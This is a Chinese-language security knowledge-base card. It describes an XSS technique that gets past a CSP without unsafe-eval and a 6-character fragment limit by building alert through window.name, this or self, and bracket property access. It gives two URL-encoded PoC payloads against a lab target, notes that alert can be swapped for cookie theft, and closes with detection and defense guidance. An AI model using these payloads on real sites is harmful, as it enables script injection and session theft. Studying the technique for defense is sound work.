---
id: web-generic-xss-no-eval-string-to-function-window-property
title: 禁用 eval 时把字符串变成函数：借 window.name/self/this 与属性取值构造 alert 函数
type: scenario
domain: web
path: web/generic/xss
technique: xss-no-eval-string-to-function-property-access
aliases:
- 无 eval 字符串变函数
- 属性取值取函数
- b[a] 取 alert
- this['alert']
- self['alert']
- 标签模板调用 c`16`
- CSP 禁 unsafe-eval 绕过
tags:
- web
- xss
- csp
- javascript
- filter-bypass
- property-access
- length-limit
- no-eval
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V803
  verified_at: '2026-11-15T06:02:38+08:00'
  notes: 已对照原文与全部21张图片核对：xsstest16 禁 eval + 6字符上限，a=name/b=this/c=b[a]/c(16) 与 a='al'+拼接/self/标签模板 c`16` 两条 PoC 与图19-21一致；不使用 eval/Function 的属性取值思路核对无误；dedup_review 与理由成立；原文无组件版本；未实际执行
---

## 一句话结论

当 CSP 禁止 `unsafe-eval` 且注入点每段只允许 6 个字符、连 `a=alert`（7 字符）都写不下时，可以先用 `a=name` 从 iframe 的 `name` 取到字符串 `"alert"`，再用 `b=this` 取到窗口对象，`c=b[a]` 以方括号属性访问拿到 `window.alert` 函数，最后 `c(16)` 或 ``c`16` `` 调用执行，全程不使用 eval/Function。

## 原理

- JavaScript 的全局函数（`alert`、`fetch` 等）本质是全局对象 window 的属性；`window["alert"]` 与 `window.alert` 完全等价。只要能在运行时得到字符串 `"alert"` 和窗口对象的引用，就能用方括号属性访问取出函数，无需 `eval`。
- `name` 在脚本中就是 `window.name`，可由攻击者页面通过 `<iframe name="alert">` 任意设置；`this`（经典脚本顶层）与 `self`、`top` 都是对 window 的短引用。`a=name`、`b=this`、`c=b[a]`、`c(16)` 每段都不超过 6 字符，恰好适配本篇「同源回调脚本每段 6 字符」的环境。
- CSP 只禁用了 `unsafe-eval`（eval/Function 不可用），并没有禁止属性访问与函数调用；因此「字符串 → 属性名 → 函数引用 → 调用」这条路径完全合法，绕过了不允许 eval 的限制。
- 字符串也可不依赖 name：用 6 字符一段的赋值逐步拼接，`a='al'`、`a+='e'`、`a+='r'`、`a+='t'` 得到 `"alert"`，再 `b=self`、`c=b[a]`；调用可用标签模板 ``c`16` ``（5 字符）替代 `c(16)`，标签模板会把模板字符串数组传给函数，alert 显示时被强制转成 `"16"`。
- 控制台可验证等价性：`self["alert"]`、`top["alert"]`、`this["alert"]` 都返回 `function alert() { [native code] }`。

## 触发条件

- 代码执行环境极短：每段只能写约 6 个字符（本例为同源回调脚本的单段上限），且无法内联完整表达式。
- `eval`/`Function` 不可用：CSP 不含 `unsafe-eval`，或 eval 被黑名单过滤。
- 攻击者可控制 `window.name`（iframe name），或能通过多段赋值拼出目标函数名。
- 目标函数是全局对象属性且未被遮蔽（`alert`、`fetch`、`open` 等）；若目标函数名同样超长，可继续用属性链或拼接。

## 利用步骤

1. 确认 CSP：`default-src 'self'` 且无 `unsafe-eval`，内联脚本被拒；确认同源回调端点单段长度上限（本例 6 字符）。
2. 方案 A（name 通道）：攻击页设置 `<iframe name='alert' src='目标页?sss=...'>`。
3. 依次载入四段同源脚本：`a=name` → 字符串 `"alert"`；`b=this` → window；`c=b[a]` → alert 函数；`c(16)` → 执行。
4. 方案 B（拼接通道）：`a='al'`、`a+='e'`、`a+='r'`、`a+='t'` 拼出 `"alert"`，`b=self`、`c=b[a]`、``c`16` ``。
5. 成功后将 alert 换成真实动作，例如取 `document.cookie` 需要更长链路时，用同样方式分段取 `document`、`fetch` 等函数与对象。

## PoC

方案 A：iframe name 提供函数名，this + 属性取值取函数：

```html
<iframe name='alert' src='http://target/xsstest16/?sss=%3Cscript+src=%22px.php?callback=a=name%22%3E%3C/script%3E%3Cscript+src=%22px.php?callback=b=this%22%3E%3C/script%3E%3Cscript+src=%22px.php?callback=c=b[a]%22%3E%3C/script%3E%3Cscript+src=%22px.php?callback=c(16)%22%3E%3C/script%3E'></iframe>
```

方案 B：拼接函数名 + self + 标签模板调用：

```text
http://target/xsstest16/?sss=%3Cscript+src=%22px.php?callback=a=%27al%27%22%3E%3C/script%3E%3Cscript+src=%22px.php?callback=a%252b=%27e%27%22%3E%3C/script%3E%3Cscript+src=%22px.php?callback=a%252b=%27r%27%22%3E%3C/script%3E%3Cscript+src=%22px.php?callback=a%252b=%27t%27%22%3E%3C/script%3E%3Cscript+src=%22px.php?callback=b=self%22%3E%3C/script%3E%3Cscript+src=%22px.php?callback=c=b[a]%22%3E%3C/script%3E%3Cscript+src=%22px.php?callback=c`16`%22%3E%3C/script%3E
```

等价控制台验证：

```javascript
a = self["alert"];   // function alert() { [native code] }
b = top["alert"];    // function alert() { [native code] }
c = this["alert"];   // function alert() { [native code] }
a(1); b(2); c(3);
```

## 变体与关联

- 环境与分片载体见 [[web-generic-xss-csp-self-callback-perload-char-limit-staging]]：CSP `'self'` + 同源回调脚本，单段 7 字符时 `a=alert` 直接可用，本卡处理更紧的 6 字符且禁 eval 情形。
- 若 CSP 放开 `unsafe-eval`，可直接分段取得 eval 并用 eval(name) 执行任意长载荷，见 [[web-generic-xss-csp-unsafe-eval-name-externalized-staged-eval]]。
- 关键字拆分构造的通用技巧（`window['al'+'ert']`、`String.fromCharCode`、`atob`）见 [[web-generic-xss-eval-blacklist-length-filter-bypass]]；本卡不使用 eval/Function，只靠已有全局属性的运行时取值。
- 若连 `b[a]` 的方括号也被过滤，可尝试 `with`、解构、`Reflect.get` 等替代取值方式，但通常长度会更紧张。
- `window.name` 作为可控输入的通病也可用于 DOM Clobbering/CSRF，参见 [[web-generic-xss-csp-dangling-markup-base-target-window-name-csrf]]。

## 检测与防御

- 防御：CSP 使用 `script-src` nonce/hash 或 `strict-dynamic`，同时禁用 `unsafe-inline` 与 `unsafe-eval`；单靠禁 eval 不能阻止属性取值构造函数，必须从源头消除脚本注入。
- 防御：同源回调端点对回调参数做严格标识符白名单，禁止方括号、引号、反引号、括号、等号等字符，避免被用作任意短表达式执行载体。
- 检测：页面出现多个指向同源回调端点、callback 为 `a=name`、`b=this`、`c=b[a]`、``c`16` `` 等超短片段的 `<script>` 加载。
- 检测：iframe 的 name 为 `alert`、`fetch` 等全局函数名且 src 指向业务页面；结合 CSP 违规报告关联分析。
- 防御：前端审查全局对象属性访问模式（`self[...]`、`top[...]`、`this[...]`）与异常标签模板调用；业务页面不要信任 `window.name`。
